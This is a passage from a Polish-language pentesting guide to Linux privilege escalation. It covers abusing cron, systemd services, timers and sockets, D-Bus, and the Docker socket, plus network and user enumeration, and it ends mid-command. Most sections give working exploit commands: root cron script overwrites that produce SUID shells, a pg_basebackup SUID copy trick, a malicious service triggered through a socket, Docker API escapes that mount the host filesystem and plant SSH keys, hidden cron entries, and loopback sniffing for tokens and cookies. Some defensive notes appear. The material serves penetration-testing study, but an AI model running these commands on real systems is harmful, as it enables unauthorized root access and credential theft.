Prześledź rzeczywisty zaplanowany skrypt oraz dosłowną ścieżkę wejściową pliku, który otwiera. Nawet jeśli sam plik dziennika nie jest zapisywalny, użytkownik, który może zapisywać w jego katalogu nadrzędnym z prawem przechodzenia przez niego i bez sticky bitu, może być w stanie podmienić wpis katalogowy; polecenie `namei -l` pomaga rozróżnić te uprawnienia. Inna zapisywalna ścieżka dziennika, niedostępny do odczytu harmonogram zadań lub parser, który nigdy nie interpretuje tego pola jako arytmetyki Basha, nie potwierdzają istnienia tej ścieżki ataku.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Nadpisywanie skryptu crona i dowiązanie symboliczne

Jeśli **możesz modyfikować skrypt cron** uruchamiany przez roota, możesz bardzo łatwo uzyskać powłokę:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Jeśli skrypt uruchamiany przez roota używa **katalogu, do którego masz pełny dostęp**, być może przyda się usunąć ten katalog i **utworzyć dowiązanie symboliczne do innego katalogu** , w którym znajduje się kontrolowany przez ciebie skrypt

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Weryfikacja dowiązań symbolicznych i bezpieczniejsza obsługa plików

Podczas analizy uprzywilejowanych skryptów lub plików binarnych, które odczytują lub zapisują pliki według ścieżki, sprawdź, jak obsługiwane są dowiązania:

- `stat()` podąża za dowiązaniem symbolicznym i zwraca metadane celu.
- `lstat()` zwraca metadane samego dowiązania.
- `readlink -f` i `namei -l` pomagają ustalić ostateczny cel oraz wyświetlają uprawnienia każdego elementu ścieżki.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Bezpieczniejsze wzorce ochrony przed sztuczkami z dowiązaniami symbolicznymi dla osób odpowiedzialnych za obronę i programistów obejmują:

- `O_EXCL` z `O_CREAT`: przerwij, jeśli ścieżka już istnieje (blokuje dowiązania lub pliki utworzone wcześniej przez atakującego).
- `openat()`: wykonuj operacje względem zaufanego deskryptora pliku katalogu.
- `mkstemp()`: atomowo twórz pliki tymczasowe z bezpiecznymi uprawnieniami.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Niestandardowe, podpisane pliki binarne cron z zapisywalnym ładunkiem
Zwykły użytkownik, który może zapisywać dokładnie ten plik binarny, który uruchamia zadanie cron roota, może przekroczyć granicę uprawnień, ale niestandardowa kontrola podpisu może odrzucić niepodpisany zamiennik. W udokumentowanym przypadku plik ELF należący do roota miał tryb `0760`, co pozwalało członkowi jego grupy na zapis, a właścicielowi będącemu rootem na jego uruchamianie. Widoczny ślad procesów pokazał, że `objcopy` wyodrębniał `.text_sig` przed uruchomieniem pliku binarnego przez zadanie; pełny skrypt weryfikujący nie był dostępny do odczytu.<sup>[[2]](#references)</sup>

Użyty zamiennik został podpisany wykradzionym prywatnym materiałem do podpisywania za pomocą narzędzia do podpisywania plików ELF. Dokumentacja [formatu](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) opisuje sekcję podpisu utworzoną na podstawie sekcji `.text` pliku wykonywalnego. Nie wykazano, że samo dodanie certyfikatu lub pasującego ciągu do `.text_sig` spełnia wymagania niewidocznego weryfikatora. Zanim uznasz, że zapisywalny, podpisany plik binarny można wykorzystać do ataku, sprawdź faktyczną zaplanowaną ścieżkę, efektywne uprawnienia do zapisu, uruchomienie przez roota i zasady weryfikatora. Sama sekcja `.text_sig` jest jedynie wskazówką przy analizie.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Często uruchamiane zadania cron

Możesz monitorować procesy, aby znaleźć te uruchamiane co 1, 2 lub 5 minut. Być może uda ci się to wykorzystać do eskalacji uprawnień.

Na przykład, aby **monitorować co 0,1 s przez 1 minutę**, **sortować według najmniejszej liczby uruchomień** i usuwać najczęściej uruchamiane polecenia, możesz wykonać:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Możesz też użyć** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (będzie monitorować i wyświetlać każdy uruchomiony proces).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Kopie zapasowe wykonywane jako root, które zachowują bity trybu ustawione przez atakującego (pg_basebackup)

Jeśli zadanie cron uruchamiane jako root opakowuje `pg_basebackup` (lub dowolne kopiowanie rekurencyjne) dla katalogu bazy danych, do którego możesz zapisywać, możesz umieścić w nim **plik binarny SUID/SGID** , który zostanie skopiowany ponownie jako **root:root** z tymi samymi bitami trybu do katalogu kopii zapasowej.<sup>[[26]](#references)</sup>

Typowy przebieg wykrywania (jako użytkownik bazy danych z niskimi uprawnieniami):
- Użyj `pspy`, aby wykryć zadanie cron roota wywołujące co minutę coś w rodzaju `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/`.
- Potwierdź, że możesz zapisywać w klastrze źródłowym (np. `/var/lib/postgresql/14/main`), a katalog docelowy (`/opt/backups/current`) po wykonaniu zadania należy do roota.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Działa to dlatego, że `pg_basebackup` zachowuje bity trybu plików podczas kopiowania klastra; gdy jest uruchamiany przez roota, pliki docelowe dziedziczą **własność roota + wybrane przez atakującego bity SUID/SGID**. Podatny jest każdy podobny uprzywilejowany mechanizm tworzenia kopii zapasowych lub kopiowania, który zachowuje uprawnienia i zapisuje w lokalizacji, z której można uruchamiać pliki.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Niewidoczne zadania cron

Możliwe jest utworzenie zadania cron **z dodanym znakiem powrotu karetki po komentarzu** (bez znaku nowej linii), a zadanie cron będzie działać. Przykład (zwróć uwagę na znak powrotu karetki):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Aby wykryć taki ukryty wpis, sprawdź pliki cron za pomocą narzędzi, które pokazują znaki sterujące:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Usługi

### <span class="translation-source-anchor" id="writable-service-files"></span>Pliki _.service_ z prawem zapisu

Sprawdź, czy możesz zapisywać w którymkolwiek pliku `.service`. Jeśli tak, **możesz go zmodyfikować** , aby **uruchamiał** twój **backdoor, gdy usługa zostanie** **uruchomiona**, **ponownie uruchomiona** lub **zatrzymana** (być może trzeba będzie poczekać na ponowne uruchomienie maszyny).\
Na przykład utwórz backdoor w pliku .service za pomocą **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Pliki binarne usług z prawem zapisu

Pamiętaj, że jeśli masz **uprawnienia do zapisu plików binarnych uruchamianych przez usługi**, możesz zastąpić je backdoorami, tak aby po ponownym uruchomieniu usług uruchamiane były backdoory.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>PATH systemd — ścieżki względne

Możesz sprawdzić PATH używany przez **systemd** za pomocą:

```bash
systemctl show-environment
```

Jeśli okaże się, że możesz **zapisywać** w którymkolwiek katalogu ze ścieżki, być może uda ci się **eskalować uprawnienia**. Poszukaj **ścieżek względnych używanych w plikach konfiguracji usług** , takich jak:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Następnie utwórz **plik wykonywalny** o **takiej samej nazwie jak plik binarny wskazany ścieżką względną** w zapisywalnym przez ciebie katalogu ze ścieżki systemd. Gdy usługa zostanie poproszona o wykonanie podatnej akcji (**uruchomienie**, **zatrzymanie**, **ponowne załadowanie**), zostanie uruchomiony twój **backdoor** (użytkownicy bez uprawnień zwykle nie mogą uruchamiać ani zatrzymywać usług, ale sprawdź, czy możesz użyć `sudo -l`).

**Więcej informacji o usługach znajdziesz w `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Timery**

**Timery** to pliki jednostek systemd, których nazwy kończą się na `**.timer**` i które sterują plikami `**.service**` lub zdarzeniami. **Timery** mogą służyć jako alternatywa dla crona, ponieważ obsługują zdarzenia kalendarzowe i zdarzenia monotoniczne oraz mogą działać asynchronicznie.

Możesz wyświetlić listę wszystkich timerów za pomocą:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Timery z możliwością zapisu

Jeśli możesz modyfikować timer, możesz sprawić, że będzie wykonywał niektóre jednostki systemd.unit (takie jak `.service` lub `.target`)

```bash
Unit=backdoor.service
```

W dokumentacji można przeczytać, czym jest Unit:

> Jednostka, która ma zostać aktywowana po upłynięciu czasu timera. Argumentem jest nazwa jednostki, której rozszerzenie nie brzmi „.timer”. Jeśli nie podano tej wartości, domyślnie jest to usługa o tej samej nazwie co jednostka timera, z pominięciem rozszerzenia. (Patrz wyżej). Zaleca się, aby nazwa aktywowanej jednostki i nazwa jednostki timera były identyczne, z wyjątkiem rozszerzenia.

Aby wykorzystać to uprawnienie, należy zatem:

- Znaleźć jednostkę systemd (np. `.service`), która **wykonuje zapisywalny plik binarny**
- Znaleźć jednostkę systemd, która **wykonuje ścieżkę względną** , oraz mieć **uprawnienia do zapisu** w **ścieżce PATH systemd** (aby podszyć się pod ten plik wykonywalny)

**Dowiedz się więcej o timerach, wpisując `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Włączanie timera**

Aby włączyć timer, potrzebujesz uprawnień roota i musisz wykonać:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Zwróć uwagę, że **timer** jest **aktywowany** przez utworzenie do niego dowiązania symbolicznego w `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## <span class="translation-source-anchor" id="sockets"></span>Gniazda

Gniazda domeny Unix (UDS) umożliwiają **komunikację między procesami** na tej samej lub różnych maszynach w modelach klient-serwer. Do komunikacji między komputerami wykorzystują standardowe pliki deskryptorów Unix i są konfigurowane za pomocą plików `.socket`.<sup>[[14]](#references)</sup>

Gniazda można konfigurować za pomocą plików `.socket`.

**Dowiedz się więcej o gniazdach, wpisując `man systemd.socket`.** W tym pliku można skonfigurować kilka interesujących parametrów:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Te opcje się różnią, ale ich wspólnym celem jest **wskazanie, gdzie gniazdo będzie nasłuchiwać** (ścieżka do pliku gniazda AF_UNIX, adres IPv4/6 i/lub numer portu, na którym ma nasłuchiwać itd.)
- `Accept`: Przyjmuje wartość logiczną. Jeśli **true**, dla każdego połączenia przychodzącego **uruchamiana jest instancja usługi** , której przekazywane jest wyłącznie gniazdo połączenia. Jeśli **false**, wszystkie gniazda nasłuchujące są **przekazywane uruchomionej jednostce usługi**, a dla wszystkich połączeń uruchamiana jest tylko jedna jednostka usługi. Ta wartość jest ignorowana w przypadku gniazd datagramowych i potoków FIFO, które zawsze obsługuje pojedyncza jednostka usługi. **Domyślnie false**. Ze względu na wydajność zaleca się pisać nowe demony wyłącznie w sposób zgodny z `Accept=no`.
- `ExecStartPre`, `ExecStartPost`: Przyjmują jeden lub więcej wierszy poleceń, które są **wykonywane przed** lub **po** **utworzeniu** i powiązaniu nasłuchujących **gniazd** /potoków FIFO. Pierwszym elementem wiersza poleceń musi być bezwzględna nazwa pliku, po której następują argumenty procesu.
- `ExecStopPre`, `ExecStopPost`: Dodatkowe **polecenia** , które są **wykonywane przed** lub **po** zamknięciu nasłuchujących **gniazd**/FIFO, które są odpowiednio **zamykane** i usuwane.
- `Service`: Określa nazwę jednostki **usługi** , którą należy **aktywować** po **nadejściu ruchu**. To ustawienie jest dozwolone tylko dla gniazd z opcją Accept=no. Domyślnie jest to usługa o tej samej nazwie co gniazdo (z podmienionym sufiksem). W większości przypadków użycie tej opcji nie powinno być konieczne.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Zapisywalne pliki .socket

Jeśli znajdziesz **zapisywalny** plik `.socket`, możesz **dodać** na początku sekcji `[Socket]` coś takiego: `ExecStartPre=/home/kali/sys/backdoor`, a backdoor zostanie uruchomiony przed utworzeniem gniazda. Dlatego **prawdopodobnie trzeba będzie poczekać na ponowne uruchomienie komputera.**\
_Pamiętaj, że system musi korzystać z konfiguracji tego pliku gniazda, w przeciwnym razie backdoor nie zostanie uruchomiony_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Aktywacja gniazda + zapisywalna ścieżka jednostki (utworzenie brakującej usługi)

Inną błędną konfiguracją o dużym wpływie jest:

- jednostka gniazda z `Accept=no` i `Service=<name>.service`
- brak wskazanej jednostki usługi
- atakujący może zapisywać w `/etc/systemd/system` (lub innej ścieżce wyszukiwania jednostek)

W takim przypadku atakujący może utworzyć `<name>.service`, a następnie wywołać ruch do gniazda, aby systemd załadował nową usługę i uruchomił ją jako root.

Szybki przebieg:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Zapisywalne gniazda

Jeśli **znajdziesz zapisywalne gniazdo** (_mówimy teraz o gniazdach Unix, a nie o plikach konfiguracyjnych `.socket`_), możesz **komunikować się** z tym gniazdem i być może wykorzystać lukę w zabezpieczeniach.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Wyliczanie gniazd Unix

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Połączenie surowe

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Przykład wykorzystania:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>Gniazda HTTP

Pamiętaj, że mogą istnieć **gniazda nasłuchujące żądań HTTP** (_nie chodzi mi o pliki .socket, lecz o pliki pełniące funkcję gniazd Unix_). Możesz to sprawdzić za pomocą:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Jeśli gniazdo **odpowiada na żądanie HTTP** , możesz się z nim **komunikować** i być może **wykorzystać jakąś lukę w zabezpieczeniach**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Zapisywalne gniazdo Dockera

Gniazdo Dockera, często znajdujące się w `/var/run/docker.sock`, jest krytycznym plikiem, który należy odpowiednio zabezpieczyć. Domyślnie zapis jest dozwolony dla użytkownika `root` i członków grupy `docker`. Dostęp do zapisu do tego gniazda może prowadzić do eskalacji uprawnień. Oto omówienie, jak można to zrobić, oraz alternatywne metody na wypadek, gdy interfejs Docker CLI jest niedostępny.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Eskalacja uprawnień za pomocą Docker CLI**

Jeśli masz dostęp do zapisu do gniazda Docker, możesz eskalować uprawnienia za pomocą następujących poleceń:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Te polecenia pozwalają uruchomić kontener z dostępem na poziomie roota do systemu plików hosta.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Bezpośrednie użycie API Dockera**

Jeśli interfejs Docker CLI jest niedostępny, gniazdo Dockera nadal można wykorzystać za pomocą surowych żądań HTTP przez gniazdo Unix. Najbardziej niezawodny sposób postępowania to:

- utworzenie długotrwałego kontenera pomocniczego z podmontowanym katalogiem głównym hosta
- uruchomienie go
- utworzenie instancji `exec` wewnątrz tego kontenera pomocniczego
- uruchomienie instancji `exec` i odczytanie danych wyjściowych za pośrednictwem API

**Wyświetlenie listy obrazów Dockera**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Utworzenie i uruchomienie kontenera pomocniczego**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Utworzenie instancji exec**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Uruchomienie instancji exec i odczytanie danych wyjściowych**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Ten sposób jest zazwyczaj bardziej niezawodny niż próby ręcznego sterowania `attach` za pomocą `socat` lub `nc -U`. Gdy możesz utworzyć kontener pomocniczy z `/:/host`, możesz użyć dodatkowych instancji `exec`, aby odczytać pliki, takie jak `/host/root/...`, dodać klucze SSH w `/host/root/.ssh` lub zmodyfikować pliki startowe hosta.

### <span class="translation-source-anchor" id="others"></span>Inne

Pamiętaj, że jeśli masz uprawnienia do zapisu do gniazda Dockera, ponieważ jesteś **członkiem grupy `docker`** , masz [**więcej sposobów eskalacji uprawnień**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Jeśli [**API Dockera nasłuchuje na porcie** , możesz również je przejąć](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Sprawdź **więcej sposobów na ucieczkę z kontenerów lub nadużywanie środowisk uruchomieniowych kontenerów w celu eskalacji uprawnień** :


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Eskalacja uprawnień w Containerd (ctr)

Jeśli okaże się, że możesz użyć polecenia **`ctr`** , przeczytaj następną stronę, ponieważ **możesz wykorzystać je do eskalacji uprawnień**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Eskalacja uprawnień w **RunC**

Jeśli okaże się, że możesz użyć polecenia **`runc`** , przeczytaj poniższą stronę, ponieważ **możesz wykorzystać tę możliwość do eskalacji uprawnień**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus to zaawansowany **system komunikacji międzyprocesowej (IPC)** , który umożliwia aplikacjom wydajną komunikację i wymianę danych. Zaprojektowany z myślą o nowoczesnych systemach Linux, oferuje solidne środowisko do różnych form komunikacji między aplikacjami.<sup>[[16]](#references)</sup>

System jest wszechstronny i obsługuje podstawową komunikację IPC, która usprawnia wymianę danych między procesami, przypominając **rozszerzone gniazda domeny UNIX**. Ponadto ułatwia rozgłaszanie zdarzeń lub sygnałów, zapewniając płynną integrację komponentów systemu. Na przykład sygnał demona Bluetooth o połączeniu przychodzącym może spowodować wyciszenie odtwarzacza muzyki, poprawiając komfort użytkownika. Dodatkowo D-Bus obsługuje system obiektów zdalnych, upraszczając żądania usług i wywołania metod między aplikacjami oraz usprawniając procesy, które tradycyjnie były złożone.

D-Bus działa w oparciu o **model zezwalania i odmawiania**, zarządzając uprawnieniami do wysyłania wiadomości (wywołań metod, emisji sygnałów itp.) na podstawie łącznego działania pasujących reguł zasad. Zasady te określają interakcje z magistralą i mogą umożliwiać eskalację uprawnień przez wykorzystanie tych uprawnień.

Przykład takiej zasady w pliku `/etc/dbus-1/system.d/wpa_supplicant.conf` przedstawia uprawnienia użytkownika root do bycia właścicielem, wysyłania wiadomości do oraz odbierania wiadomości od `fi.w1.wpa_supplicant1`.

Zasady bez określonego użytkownika lub grupy mają zastosowanie do wszystkich, a zasady kontekstu „default” dotyczą wszystkich przypadków, których nie obejmują inne, bardziej szczegółowe zasady.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Dowiedz się tutaj, jak wyliczać zasoby komunikacji D-Bus i wykorzystywać je:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Sieć**

Zawsze warto zbadać sieć i ustalić pozycję maszyny.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Ogólne rozpoznanie

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Jeśli aktywny wpis `/etc/inetd.conf` uruchamia jako root usługę `telnetd` z pakietu GNU Inetutils, sprawdź skonfigurowaną wersję pliku binarnego oraz lokalny port nasłuchujący, nawet jeśli jest on przypisany wyłącznie do interfejsu loopback. W wersjach GNU Inetutils od 1.9.3 do 2.7 występowało [obejście uwierzytelniania Telnet](https://seclists.org/oss-sec/2026/q1/89), w którym podana przez klienta wartość `USER` trafiała do `login -f` (CVE-2026-24061). Proces lub ciąg wersji jest jedynie wskazówką; przed uznaniem usługi za podatną sprawdź status poprawek dostawcy i działający demon. Więcej informacji zawiera [przewodnik po Telnecie](../../../network-services-pentesting/pentesting-telnet.md).

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Szybka wstępna diagnostyka filtrowania ruchu wychodzącego

Jeśli host może wykonywać polecenia, ale połączenia zwrotne nie działają, szybko sprawdź filtrowanie DNS, transportu, serwera proxy i tras:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Otwarte porty

Zawsze sprawdzaj usługi sieciowe działające na maszynie, z którymi nie można było wejść w interakcję przed uzyskaniem do niej dostępu:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Klasyfikuj porty nasłuchujące według adresu powiązania:

- `0.0.0.0` / `[::]`: dostępne na wszystkich lokalnych interfejsach.
- `127.0.0.1` / `::1`: tylko lokalne (dobrzy kandydaci do tunelowania/przekierowania).
- Określone wewnętrzne adresy IP (np. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): zwykle dostępne tylko z sieci wewnętrznych.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Procedura analizy usług dostępnych tylko lokalnie

Po przejęciu hosta usługi nasłuchujące na `127.0.0.1` często po raz pierwszy stają się dostępne z poziomu powłoki. Szybka lokalna procedura wygląda następująco:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>LinPEAS jako skaner sieciowy (tryb tylko do skanowania sieci)

Oprócz lokalnych kontroli pod kątem podniesienia uprawnień linPEAS może działać jako wyspecjalizowany skaner sieciowy. Korzysta z dostępnych plików binarnych w `$PATH` (zwykle `fping`, `ping`, `nc`, `ncat`) i nie instaluje żadnych narzędzi.

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

Jeśli podasz `-d`, `-p` lub `-i` bez `-t`, linPEAS będzie działać wyłącznie jako skaner sieciowy (pomijając pozostałe kontrole pod kątem podniesienia uprawnień).

### <span class="translation-source-anchor" id="sniffing"></span>Nasłuchiwanie ruchu

Sprawdź, czy możesz przechwytywać ruch sieciowy. Jeśli tak, być może uda ci się zdobyć dane uwierzytelniające.

```
timeout 1 tcpdump
```

Szybkie, praktyczne kontrole:

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

Interfejs loopback (`lo`) jest szczególnie cenny po uzyskaniu dostępu, ponieważ wiele usług dostępnych tylko wewnętrznie udostępnia tam tokeny/pliki cookie/dane uwierzytelniające:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Przechwyć teraz, przeanalizuj później:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Użytkownicy

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Ogólna enumeracja

Sprawdź, **kim** jesteś, jakie masz **uprawnienia** , jacy **użytkownicy** znajdują się w systemie, którzy mogą się **logować** , a którzy mają **uprawnienia roota:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>Wysoki UID

Niektóre wersje Linuksa były podatne na błąd, który pozwala użytkownikom z **UID > INT_MAX** podnieść uprawnienia. Więcej informacji: [tutaj](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [tutaj](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) i [tutaj](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Wykorzystaj tę podatność** , używając: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Grupy

Sprawdź, czy **należysz do jakiejś grupy** , która może zapewnić ci uprawnienia roota:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Schowek

Sprawdź, czy w schowku znajduje się coś interesującego (jeśli to możliwe)

```bash
if [ `which xclip 2>/dev/null` ]; then
